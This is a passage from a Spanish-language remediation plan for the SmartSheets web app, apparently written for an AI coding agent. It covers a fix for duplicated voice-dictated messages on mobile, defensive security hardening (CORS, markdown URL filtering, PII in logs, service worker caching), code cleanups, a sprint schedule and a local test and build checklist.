3. **Recomendado:** hacer (1) primero (fix quirúrgico) y dejar (2) para refactor posterior.

**No tocar:** La firma `execute` delas tools, ni los documentos de parámetros. Solo la lógica del cálculo de columna.

**Verificación:**
- Test nuevo creando hoja de 30 columnas y registrando en la columna 30 — debe caer en `AD`, no en `Z`.
- Tests existentes de `test_tools.py` siguen pasando.

---

# SECCIÓN C — Correcciones CRÍTICAS de Frontend/Móvil (M8: duplicación de mensajes por voz)

## C1. M8 — Duplica mensajes transcritos por voz en móvil

**Archivos:** `apps/web/src/hooks/useSpeechRecognition.ts:90-106`, `apps/web/src/components/ChatUI.tsx:64-114`

**Síntoma reportado por el usuario:** en el móvil, los mensajes dictados por voz se duplican — llega el texto dos veces al backend.

### Análisis de la causa raíz (3 bugs combinados)

**Bug C1.A — `useSpeechRecognition.ts:90-106`: no dedupe por `resultIndex`**
```ts
recognition.onresult = (event: SpeechRecognitionEvent) => {
  if (stopped) return;
  let newFinal = "";
  let interimText = "";
  for (let i = event.resultIndex; i < event.results.length; i++) {
    const result = event.results[i];
    if (result.isFinal) {
      newFinal += result[0].transcript;
    } else {
      interimText += result[0].transcript;
    }
  }
  accumulatedFinal += newFinal;   // ← acumula sin dedupe
  setTranscript(accumulatedFinal + (interimText ? " " + interimText : ""));
};
```
En Android Chrome, el motor de voz puede **re-emite un `result.isFinal` para un `resultIndex` ya procesado** en el siguiente disparo de `onresult`. Como `accumulatedFinal += newFinal` no verifica que ese `resultIndex` no fue ya agregado, el transcript se duplica. La variable `accumulatedFinal` crece indefinidamente con cada duplicación.

**Bug C1.B — `ChatUI.tsx:84-98` (`handleKeyDown`):TextField Enter** dispara `send` dos veces
```ts
const handleKeyDown = (e: KeyboardEvent<HTMLTextAreaElement>) => {
  if (e.key === "Enter" && !e.shiftKey) {
    e.preventDefault();
    const text = input.trim();
    if (!text || loading) return;
    if (isListening) stopListening();
    resetTranscript();
    setInput("");
    if (inputRef.current) inputRef.current.style.height = "auto";
    send(text);   // ← send #1
  }
};
```
Aunque `e.preventDefault()` debería frenar el submit del form, **en móviles con IME/autocorrector (Gboard, SwiftKey), `keydown` Enter no siempre frena el `submit` siguiente**. Resultado: el form dispara `handleSubmit` (línea 64-72) que llama `send` por segunda vez. Especialmente grave tras dictar voz: el IME emite Enter "fantasma" para confirmar el texto dictado → doble `send`.

**Bug C1.C — `ChatUI.tsx:100-114` (`handleMicClick`): ya envía, pero el Enter siguiente dispara `send` nuevamente**
```ts
const handleMicClick = () => {
  if (isListening) {
    stopListening();
    if (input.trim()) {
      const text = input.trim();
      resetTranscript();
      setInput("");
      send(text);   // ← send #1 desde mic
    }
  } else {
    resetTranscript();
    setInput("");
    startListening();
  }
};
```
Durante dictado, `useEffect` en `ChatUI.tsx:29-33` actualiza `input` con cada cambio de `transcript`. Tras stop, el IME Android puede emitir Enter → `handleKeyDown` → `send` por segunda vez.

### Solución esperada (fix quirúrgico, sin romper la UX existente)

**Fix C1.A — en `useSpeechRecognition.ts`: tracking por `resultIndex` máximo**
```ts
recognition.onresult = (event: SpeechRecognitionEvent) => {
  if (stopped) return;

  // Track del último resultIndex final ya procesado
  let appendedFinalChars = 0;   // char count de finals ya agregados

  // Recorrer solo resultados NUEVOS a partir del último resultIndex procesado
  for (let i = event.resultIndex; i < event.results.length; i++) {
    const result = event.results[i];
    if (result.isFinal) {
      const t = result[0].transcript;
      // Dedupe: solo agregar si no fue ya agregado
      if (i >= lastFinalIndexRef.current) {
        accumulatedFinal += (accumulatedFinal && !accumulatedFinal.endsWith(" ") ? " " : "") + t;
        lastFinalIndexRef.current = i + 1;
      }
    } else {
      interimText += result[0].transcript;
    }
  }

  setTranscript(accumulatedFinal + (interimText ? " " + interimText : ""));
};
```
- Agregar `const lastFinalIndexRef = useRef(0)` en el hook.
- Resetear `lastFinalIndexRef.current = 0` al hacer `startListening` (línea 80-122) y `resetTranscript`.

**Fix C1.B — en `ChatUI.tsx`: nunca llamar `send` desde `handleKeyDown`**
```ts
const handleKeyDown = (e: KeyboardEvent<HTMLTextAreaElement>) => {
  if (e.key === "Enter" && !e.shiftKey) {
    e.preventDefault();
    // NO llamar a send aquí. Solo prevenir y dejar que onSubmit del form haga send.
    // Esto evita el doble send en móviles donde preventDefault no frena el submit.
    e.currentTarget.form?.requestSubmit();
    // Resetear altura
    if (inputRef.current) inputRef.current.style.height = "auto";
  }
};
```
- `handleSubmit` (línea 64-72) queda como único punto de `send`.
- Esto elimina la race entre keydown y submit.

**Fix C1.C — en `handleMicClick`: no enviar al detener; dejar que usuario presione enviar**
Cambiar UX:
```ts
const handleMicClick = () => {
  if (isListening) {
    stopListening();
    // NO enviar automáticamente. Dejar el texto en el input para que el usuario revise
    // y presione Enviar (touch o Enter). El input NO debe estar disabled cuando !isListening.
  } else {
    resetTranscript();
    setInput("");
    startListening();
  }
};
```
- Si se prefiere preservar envío automático (UX actual), usar un `ref` guard:
  ```ts
  const justSentRef = useRef(false);

  const handleSubmit = (e: FormEvent) => {
    e.preventDefault();
    const text = input.trim();
    if (!text || loading || justSentRef.current) return;
    if (isListening) stopListening();
    resetTranscript();
    setInput("");
    justSentRef.current = true;
    send(text);
    setTimeout(() => { justSentRef.current = false; }, 500);  // debounce 500ms
  };
```
- Aplicar el mismo guard en `handleMicClick` antes del `send` para bloquear un segundo `send` desde el Enter del IME.

**Registro del textarea `disabled` (línea 152):**
```tsx
disabled={loading || isListening}
```
Mientras dicta, el usuario no puede tocar el input. Sin embargo, tras stop, NO está disabled — el IME puede emitir Enter. Por eso el guard `justSentRef` es importante.

### Verificación
- **Móvil Android (Chrome + Gboard):** dictar un texto "Hola" → al presionar el botón Stop → el backend recibe **1 solo** mensaje "Hola" (no 2).
- **Desktop:** escribir "Hola" + Enter → 1 solo mensaje.
- **Desktop:** escribir "Hola" + click Enviar → 1 solo mensaje.
- **Transcripción parcial + final:** durante el dictado, el texto no se acumula duplicado.

### No tocar
- `MessageBubble.tsx` (render OK).
- La lógica de streaming SSE en `useChat.ts` (excepto el fallback de `send` duplicado que se cubre en B3; si B3 está hecho, el fallback de `useChat.ts:97-110` solo se dispara en error real).

---

# SECCIÓN D — Correcciones IMPORTANTES de Seguridad (M1–M7)

## D1. M1 — PII en logs

**Archivos:** `backend/services/hybrid_storage.py:83,105,113,134,152,167`, `services/sheets_service.py:184`, `tools/sheets/actualizar_registro.py:125-128`

**Problema:** Se loguean `values` completos (emails, teléfonos, importes) en `data/api.log` en claro.

**Solución esperada:**
- Reemplazar `logger.info("...%s", values)` por `logger.info("...range=%s, rows=%d", range_name, len(values))`.
- En `actualizar_registro.py:125-128`, NO loguear `old_val` ni `new_value`. Solo `columna`, `fila`, `ok`.

**No tocar:** La firma de `append_row`/`update_row`. Solo el contenido de los logs.

---

## D2. M2 — CORS misconfig

**Archivo:** `backend/api/main.py:46-48`

**Solución esperada:**
- Validar que cada origin en `CORS_ORIGINS` empiece con `https://` (o sea `http://localhost*` en dev).
- Rechazar `*` (lanzar `ValueError` al arranque si se detecta).
- Limitar `allow_methods` a `["GET", "POST", "DELETE"]` (los usados). Quitar `PUT` si se eliminó el `PUT /api/config` (A8).

**No tocar:** `allow_credentials=True` (necesario si en futuro hay cookies). Solo validar orígenes.

---

## D3. M3 — Markdown sin whitelist de URLs

**Archivo:** `apps/web/src/components/MessageBubble.tsx:49-51`

**Solución esperada:**
```tsx
import ReactMarkdown, { type UrlTransform } from "react-markdown";
import remarkGfm from "remark-gfm";

const SAFE_URL = /^https?:\/\/(localhost:3000|[\w-]+\.up\.railway\.app)/i;
const urlTransform: UrlTransform = (url) => SAFE_URL.test(url) ? url : "#";

const LinkComponent = ({ href, children, ...props }) => (
  <a href={href} target="_blank" rel="noopener noreferrer" {...props}>{children}</a>
);

<ReactMarkdown
  remarkPlugins={[remarkGfm]}
  urlTransform={urlTransform}
  components={{ a: LinkComponent }}
>
  {displayContent}
</ReactMarkdown>
```

**No tocar:** El resto del componente. Solo el bloque `<ReactMarkdown>`.

---

## D4. M4 — Service Worker cachea indiscriminadamente

**Archivo:** `apps/web/public/sw.js:23-35`

**Solución esperada:**
```js
self.addEventListener("fetch", (event) => {
  if (event.request.method !== "GET") return;
  const url = new URL(event.request.url);

  // No interceptar cross-origin
  if (url.origin !== self.location.origin) return;

  // No cachear rutas /api/* (siempre frescas)
  if (url.pathname.startsWith("/api/")) return;

  // Navigate requests: network-first (HTML siempre fresco)
  if (event.request.mode === "navigate") {
    event.respondWith(
      fetch(event.request)
        .then((r) => { const c = r.clone(); caches.open(CACHE_NAME).then((cache) => cache.put(event.request, c)); return r; })
        .catch(() => caches.match(event.request).then((r) => r || caches.match("/")))
    );
    return;
  }

  // Resto (assets _next/static, imágenes): stale-while-revalidate
  event.respondWith(
    caches.match(event.request).then((cached) => {
      const fetchPromise = fetch(event.request).then((r) => {
        const c = r.clone();
        caches.open(CACHE_NAME).then((cache) => cache.put(event.request, c));
        return r;
      });
      return cached || fetchPromise;
    })
  );
});
```

**No tocar:** El bloque `install`/`activate` actual. Solo el handler `fetch`.

---

## D5. M5 — `dangerouslySetInnerHTML` + script inline

**Archivo:** `apps/web/src/app/layout.tsx:33-45`

**Solución esperada:**
1. Eliminar el bloque `<script dangerouslySetInnerHTML>` del `layout.tsx`.
2. Mover toda la lógica a un nuevo componente `apps/web/src/components/InstallBanner.tsx` usando `useEffect` + `useState`:
```tsx
"use client";
import { useEffect, useState } from "react";

interface BeforeInstallPromptEvent extends Event {
  prompt: () => Promise<void>;
  userChoice: Promise<{ outcome: "accepted" | "dismissed" }>;
}

export default function InstallBanner() {
  const [deferred, setDeferred] = useState<BeforeInstallPromptEvent | null>(null);

  useEffect(() => {
    const handler = (e: Event) => { e.preventDefault(); setDeferred(e as BeforeInstallPromptEvent); };
    window.addEventListener("beforeinstallprompt", handler);
    return () => window.removeEventListener("beforeinstallprompt", handler);
  }, []);

  useEffect(() => {
    if ("serviceWorker" in navigator) {
      navigator.serviceWorker.register("/sw.js").catch(() => {});
    }
  }, []);

  if (!deferred) return null;

  const install = async () => { await deferred.prompt(); await deferred.userChoice; setDeferred(null); };

  return (
    <div className="install-banner" style={{ }}>
      <span>📱 Instalar SmartSheets</span>
      <button onClick={install} id="install-btn">Instalar</button>
    </div>
  );
}
```
3. Importar `InstallBanner` en `layout.tsx` (o `page.tsx`) y renderizarlo dentro del `<body>`.
4. Los estilos inline pueden migrarse a clases Tailwind en `globals.css`. (Opcional pero recomendado.)

**Beneficio:** Permite que el CSP de A7 use `script-src 'self'` (sin `'unsafe-inline'`) en overhaul siguiente.

**No tocar:** El resto del `layout.tsx` (metadata, viewport, html/body). Solo eliminar el script-inline y agregar `<InstallBanner />`.

---

## D6. M6 — API_BASE no valida protocolo

**Archivo:** `apps/web/src/lib/api.ts:3`

**Solución esperada:**
```ts
function resolveApiBase(): string {
  const raw = (typeof process !== "undefined" && process.env?.NEXT_PUBLIC_API_URL) || "http://localhost:8000";
  try {
    const url = new URL(raw);
    if (!["http:", "https:"].includes(url.protocol)) {
      console.warn("API_BASE protocolo inválido:", raw);
      return "http://localhost:8000";
    }
    return url.origin.replace(/\/$/, "");
  } catch {
    console.warn("API_BASE inválida:", raw);
    return "http://localhost:8000";
  }
}

export const API_BASE = resolveApiBase();
```

**No tocar:** El resto del archivo (`ApiError`, `request`, `sendMessage`).

---

## D7. M7 — `GET /sheets/local` vuelca toda la data

**Archivo:** `backend/api/routes/sheets.py:70-90`

**Solución esperada:**
- Requiere `API_KEY` obligatoria (ya cubierto por S1).
- Paginar: aceptar `?sheet=nombre&limit=100&offset=0`.
- O bien mantener el vuelco pero solo en modo admin (separar `AdminDep` que requiera `API_KEY_ADMIN` distinta).

Solución **mínima recomendada:** paginar + requerir auth (con S1 ya hecho, queda cubierto).

**No tocar:** `GET /sheets/local` firmabilidad. Solo agregar validación + paginación.

---

# SECCIÓN E — Correcciones IMPORTANTES de Calidad (Q3–Q12)

## E1. Q3 — Eliminar `backend/config/` muerto

**Archivo:** `backend/config/settings.py` (todo el archivo), `backend/config/__init__.py`

**Verificación previa:** `grep -r "from config" backend/ | grep -v __pycache__` → debe retornar 0 resultados no-`__init__`. Si aparece un uso real, NO eliminar.

**Solución:**
- Eliminar `backend/config/settings.py` y `backend/config/__init__.py`.
- O bien, refactor (recomendado pero no obligatorio): migrar todos los `os.getenv` dispersos a un singleton `get_settings()` que sí se use. Esto reduce duplicación pero es refactor grande.
- Actualizar `CLAUDE.md` sección "Código muerto conocido" para eliminar la entrada de `config/settings.py`.

**No tocar:** `backend/api/store.py` (aunque se elimine en A8, no por Q3).

---

## E2. Q4 — Eliminar 3 endpoints stub de `sheets.py`

**Archivo:** `backend/api/routes/sheets.py:16-67`

**Endpoints a eliminar:**
- `GET /api/sheets/info` (líneas 16-36) — devuelve `"Sample Spreadsheet"` harcodeado.
- `POST /api/sheets/connect` (líneas 39-54) — endpoint placeholder.
- `POST /api/sheets/test` (líneas 57-67) — placeholder.

**Mantener:**
- `GET /api/sheets/local` (líneas 70-90) — consumido por frontend (`ConfigPanel.tsx:34`). Cubierto por D7.

**No tocar:** `sheets.py:70-90` (endpoint local). Actualizar tests `test_api.py::TestSheets` si cubren estos endpoints.

---

## E3. Q5 — Duplicación `deepseek.py` vs `openai.py`

**Archivo:** `backend/providers/deepseek.py:17-39`

**Solución esperada:**
```python
from providers.openai import OpenAIProvider

class DeepSeekProvider(OpenAIProvider):
    def __init__(self, api_key: str):
        super().__init__(api_key)
        self.client = OpenAI(api_key=api_key, base_url="https://api.deepseek.com")

    @property
    def name(self) -> str:
        return "deepseek"
```
- Mover la diferencia del orden `tool_calls` vs `content` (Q6) a un atributo configurable o sobrecargar `generate_response` si es necesario.

**No tocar:** La firma pública `BaseProvider`. La factory `providers/__init__.py:get_provider` sigue funcionando (recibe la clase).

---

## E4. Q6 — Inconsistencia orden `tool_calls`

**Archivo:** `backend/providers/openai.py:61-65`

**Problema:** OpenAI prioriza `message.content` sobre `message.tool_calls`. DeepSeek al revés. Cuando ambos existen, OpenAI descarta tool_calls → agente no ejecuta la herramienta.

**Solución esperada:**
- En `openai.py`, mover el bloque `if message.tool_calls: return message.model_dump_json()` **antes** del `if message.content:`. Idéntico a `deepseek.py`.
- Añadir test con un mock que devuelva ambos `content` y `tool_calls` y verificar que se retorna tool_calls.

---

## E5. Q7 — `ToolCall` no importado en `agent.py`

**Archivo:** `backend/agent/core/agent.py:6-11,144`

**Problema:** `def _execute_tool_cycle(self, tool_call: ToolCall, ...)` usa `ToolCall` como tipo, pero no está importado. Funciona runtime por `from __future__ import annotations` pero mypy/pyright reportarían error.

**Solución:**
```python
from agent.models import (
    AgentResponse, LLMProvider, MemoryManager, ToolCall, ToolRegistry
)
```

**Verificación:** `mypy backend/agent/core/agent.py` (opcional) o `pyright` no reporta NameError.

---

## E6. Q8 — Tests faltantes (cobertura crítica)

**Archivos:** `backend/__tests__/`

**Tests nuevos a crear:**
- `test_providers.py` — mocks de los 4 SDKs (`google-genai`, `openai`, `anthropic`, `deepseek`) para `generate_response` y `generate_response_stream`.
- `test_hybrid_storage.py` — `FakeSheetsService` (similar a `_FakeStorage` en `test_tools.py:116`) para Google conectado vs fallback a local.
- `test_auth.py` — `verify_api_key` con key correcta/incorrecta/ausente en modo prod y demo.
- `test_schema_manager.py` — heurísticas puras: `infer_column_type(["100", "200"]) == "numero"`, `_is_date("13/07/2026")`, `_is_email`, etc.
- `test_registrar_tools.py` — cubre 3 tools `registrar_*` (descubre bug Q2 tras fix), incluida hoja de 30 columnas.
- Frontend tests (pendiente, opcional en este sprint): `vitest` + `@testing-library/react`. Mínimo: smoke test de `ChatUI` y `MessageBubble`.

**No tocar:** Tests existentes (50 deben seguir pasando).

---

## E7. Q9 — Wildcards en `requirements.txt`

**Archivo:** `backend/requirements.txt`

**Solución esperada:**
1. Migrar a versiones exactas con `pip-compile` (`pip-tools`):
   ```bash
   pip install pip-tools
   pip-compile backend/requirements.txt -o backend/requirements.lock
   ```
2. Pin exacto (no wildcard) en `requirements.txt`:
   ```
   fastapi==0.115.10
   uvicorn[standard]==0.34.2
   pydantic==2.10.6
   python-dotenv==1.1.0
   google-api-python-client==2.160.2
   google-auth-httplib2==0.2.4
   google-auth-oauthlib==1.2.1
   google-genai==1.10.0
   openai==1.66.0
   anthropic==0.42.0
   python-multipart==0.0.20
   ```
   (Verificar versiones reales con `pip index versions <pkg>` antes de fijar.)
3. `python-multipart` debe ser `>=0.0.18` (CVE-2024-24762).
4. Considerar `--generate-hashes` para supply-chain security (opcional pero recomendado).

**No tocar:** Otras dependencias. Validar build Docker tras el cambio.

---

## E8. Q10 — Service Worker sin versionado

**Archivo:** `apps/web/public/sw.js:1`

**Solución:** Ver D4 (el SW nuevo resuelve cache indiscriminado). Para versionar:
- Inyectar `CACHE_NAME` desde `package.json` en build (Next.js lo permite vía `process.env.NEXT_PUBLIC_SW_VERSION`).
- O bump manual `smartsheets-v2`, `smartsheets-v3` en cada deploy (simple, menos automatizado).
- Asegurar `self.clients.claim()` (línea 19, ya está) + `skipWaiting()` (línea 9, ya está) para que el nuevo SW tome control.

---

## E9. Q11 — Historial sin truncar

**Archivo:** `backend/agent/core/agent.py:75,84`

**Problema:** `save_message` guarda el user message y el historial completo se envía al LLM sin límite → contexto crece sin cota → `context_length_exceeded` y costos crecientes.

**Solución esperada:**
1. Limitar el historial enviado al LLM a las últimas N conversaciones (p.ej. 20 mensajes) en `agent.py:84` cuando construye el array `messages`:
   ```python
   history = memory.get_history(conversation_id)[-20:]
   ```
2. Opción avanzada: sliding window con resumen de mensajes antiguos (segunda fase).
3. Validar `max_tokens` total no excede el contexto del modelo.

**No tocar:** `memory_service.py`. Solo la lectura en `agent.py`.

---

## E10. Q12 — `_execute_tool_cycle` sin cota

**Archivo:** `backend/agent/core/agent.py:144-189`

**Problema:** El loop recursivo puede encadenar tool calls indefinidamente si el LLM los genera en cadena. Costo cuadrático sin límite.

**Solución esperada:**
- Agregar un `max_tool_iterations = 10` como constante configurable.
- Contador de iteraciones en `_execute_tool_cycle`; si excede, retornar mensaje de error "Demasiadas tool calls".

**No tocar:** La lógica de tool calling. Solo agregar el contador y corte.

---

# SECCIÓN F — Correcciones MENORES (N1–N10)

## F1. N1 — Actualizar CLAUDE.md

**Archivo:** `CLAUDE.md`

**Cambios:**
- "Cobertura actual de tests / Tools: 6" → "Tools: 16" (actualmente hay 16 tests de tools).
- "48 tests" (en 2 sitios) → "50 tests".
- "hay 5 archivos con URL hardcodeada" → "1 archivo define el fallback (`lib/api.ts:3`); los 4 consumidores (`useChat`, `Sidebar`, `ConfigPanel`, `ChatUI` vía hook) importan `API_BASE` correctamente."
- "CÓDIGO MUERTO CONOCIDO / `config/settings.py`" → eliminar fila si se eliminó en E1.
- Sección "Convenciones" → añadir nota: "Los modelos Pydantic de la capa HTTP (`schemas.py`, `store.py`) pueden usar camelCase (`apiKey`, `sheetId`) para hablar con el frontend; todo lo demás mantiene snake_case."
- "Código muerto / rehype-raw" → ya eliminado, confirmar estado.

---

## F2. N2 — `logger` declarado inline

**Archivos:** `backend/agent/core/agent.py:141`, `backend/tools/sheets/actualizar_registro.py:101-102`

**Solución:** Mover a nivel módulo:
```python
import logging
logger = logging.getLogger(__name__)
```

**No tocar:** La lógica interna. Solo extraer el logger.

---

## F3. N3 — Crear `shared/__init__.py`

**Archivo:** `backend/shared/__init__.py` (crear archivo vacío)

**Motivo:** Consistencia con el resto del backend que sí tiene `__init__.py` por paquete.

---

## F4. N4 — `engines.node` y `packageManager` en package.json

**Archivos:** `package.json` raíz, `apps/web/package.json`

**Solución esperada** (en `apps/web/package.json`):
```json
{
  "name": "smartsheets-web",
  ...
  "engines": { "node": ">=22" }
}
```

**No tocar:** En `package.json` raíz (ya está limpio tras el fix de despliegue).

---

## F5. N5 — Quitar `maximumScale: 1` del viewport (accesibilidad)

**Archivo:** `apps/web/src/app/layout.tsx:15-20`

**Problema:** `maximumScale: 1` impide zoom a usuarios con baja visión (WCAG 1.4.4 AA).

**Solución esperada:** Eliminar `maximumScale: 1`. Para evitar zoom automático en inputs iOS, usar `touch-action: manipulation` en CSS o `font-size: 16px` en inputs (que previene el zoom automático iOS sin bloquear el zoom manual).

**No tocar:** Los demás campos del viewport.

---

## F6. N6 — Reemplazar `confirm()` global por modal React

**Archivo:** `apps/web/src/components/Sidebar.tsx:74`

**Solución:** Reemplazar `if (!confirm("¿Eliminar TODAS las conversaciones?"))` por un modal React controlado con `useState`. Mantiene dark mode y no bloquea el hilo JS.

**No tocar:** El resto de la lógica de Sidebar.

---

## F7. N7 — Añadir `scope` e `id` a manifest.json

**Archivo:** `apps/web/public/manifest.json`

```json
{
  "id": "/",
  "scope": "/",
  ...
}
```

---

## F8. N8 — Modelo hardcoded en `gemini.py`

**Archivo:** `backend/providers/gemini.py:18`

**Solución:** Mover `GEMINI_MODEL = "gemini-2.0-flash"` a env var `GEMINI_MODEL` con default.

---

## F9. N9 — Endpoint `list_local_sheets` tipado

**Archivo:** `backend/api/routes/sheets.py:73`

**Solución:** Cambiar `-> dict` por `-> dict[str, Any]` (importar `Any` de `typing`). Igual en `config.py:87`.

---

## F10. N10 — Stream chunks de 4 chars

**Archivo:** `backend/api/routes/chat.py:91-94`

**Solución:** Si B3 se implementó correctamente, eliminar el loop de 4 chars artificial. El streaming real (token a token) reemplaza. Si solo se hizo el keep-alive, aumentar chunk a 100 chars y bajar `sleep` a 0.01ms (más eficiente).

---

# ORDEN DE IMPLEMENTACIÓN RECOMENDADO

> **Objetivo:** cada bloque deja el proyecto funcional y con tests pasando. NO mezclarbloques.

## Sprint 1 — Bloqueantes de Producción (1-3 días)
1. **Q2** (bug datos perdidos >26 cols) — fix quirúrgico, 15 min.
2. **S1 + S9** (API_KEY obligatoria + compare_digest) — 1h.
3. **S6** (no filtrar `str(exc)` al cliente) — 30 min.
4. **S3 + S4** (fórmulas Sheets + path traversal) — 1h.
5. **S5** (max_length + rate-limit) — 1h.
6. **P5** (RotatingFileHandler) — 15 min.
7. **P4** (/health/ready) — 30 min.
8. **B3 + M8** (SSE keep-alive + duplicación voz móvil) — 2h. **Resuelve el bug reportado por el usuario.**
9. **P6** (Docker non-root + .dockerignore + multi-stage) — 1h.
10. **P8** (CI GitHub Actions) — 30 min.
11. **P1 + P2** (cachear runtime + SQLite per-thread) — 3h.
12. **P9** (modo demo 503) — 15 min.
13. **P7** (healthcheckPath en railway.json) — 15 min.

**Verificación Sprint 1:** tests 50 + nuevos pasan. `next build` OK. Manual: chat voz móvil NO duplica.

## Sprint 2 — Hardening Frontend (1-2 días)
14. **S7** (CSP + headers) — 30 min.
15. **M5** (InstallBanner como componente React) — 1h.
16. **M3** (urlTransform react-markdown) — 30 min.
17. **M6** (validar API_BASE protocolo) — 15 min.
18. **M4 + Q10** (SW cache filtrado + versionar CACHE_NAME) — 1h.
19. **S2** (owner_id en conversaciones) — 3h (migración SQLite).
20. **S8 + Q1 + E2** (eliminar `PUT /api/config`, `POST /test-key`, endpoints stub `sheets.py`) — 1h.
21. **D2** (validar CORS) — 15 min.

## Sprint 3 — Limpieza y Calidad (2-3 días)
22. **Q3** (eliminar `config/settings.py`) — 30 min.
23. **Q5 + Q6** (DeepSeek hereda OpenAI + orden tool_calls) — 2h.
24. **Q7** (import ToolCall) — 5 min.
25. **Q11 + Q12** (historial truncado + cota tool cycle) — 1h.
26. **E6** (Q8 — añadir tests faltantes) — 1-2 días.
27. **E7** (Q9 — pin versiones requirements.txt) — 30 min.
28. **D1** (PII en logs) — 30 min.
29. **N1–N10** (limpieza: CLAUDE.md, logger inline, `__init__.py`, engines, viewport, confirm, manifest, modelo Gemini, tipados, chunks SSE) — 2h.

## Sprint 4 — Etapa 2 SaaS (futuro, no incluido en esta auditoría)
- Postgres en Railway plugin.
- Auth con usuarios (Google/Magic Link).
- Multi-tenant con `org_id` en todas las tablas.
- Sliding window de conversaciones + resumen.

---

# APÉNDICE — Comandos útiles

```bash
# Backend tests (50 actuales)
cd backend && python -m pytest __tests__/ -q

# Backend tests + coverage (requiere pip install pytest-cov)
cd backend && python -m pytest __tests__/ --cov=. --cov-report=term-missing

# Frontend build
cd apps/web && rm -rf .next && npx next build

# Frontend typecheck sin build
cd apps/web && npx tsc --noEmit

# Build del Docker backend (simula Railway)
docker build -f docker/Dockerfile.backend -t smartsheets-backend .
docker run --rm -p 8000:8000 -e PORT=8000 smartsheets-backend

# Probar SSE con heartbeat
curl -N -X POST http://localhost:8000/api/chat/stream \
  -H "Content-Type: application/json" \
  -d '{"message":"Hola"}'

# Verificar health
curl http://localhost:8000/health/ready

# Verificar auth
curl -w "%{http_code}\n" http://localhost:8000/api/chat/conversations   # 401
curl -H "X-API-Key: test" http://localhost:8000/api/chat/conversations  # 200
```

---

# CHECKLIST FINAL DE ACEPTACIÓN

Antes de marcar la auditoría como cerrada, el agente IA debe confirmar:

```
□ PASO 0 ejecutado: tests + build verde al inicio
□ Sprint 1 completo: 13 ítems
□ Sprint 2 completo: 8 ítems
□ Sprint 3 completo: 9 ítems
□ Tests >= 50 originales + NUEVOS siguen pasando
□ npm run build OK
□ docker build OK con USER non-root
□ curl /health/ready → 200 con todo configurado / 503 si falta algo
□ Manual: chat voz en móvil Android NO duplica mensajes
□ Manual: chat streaming NO dispara segunda petición a /api/chat
□ .github/workflows/ci.yml existe y pasa
□ Commit final en rama main, push a github.com/tecnochat/SmartShhets
```

**Fin del documento.**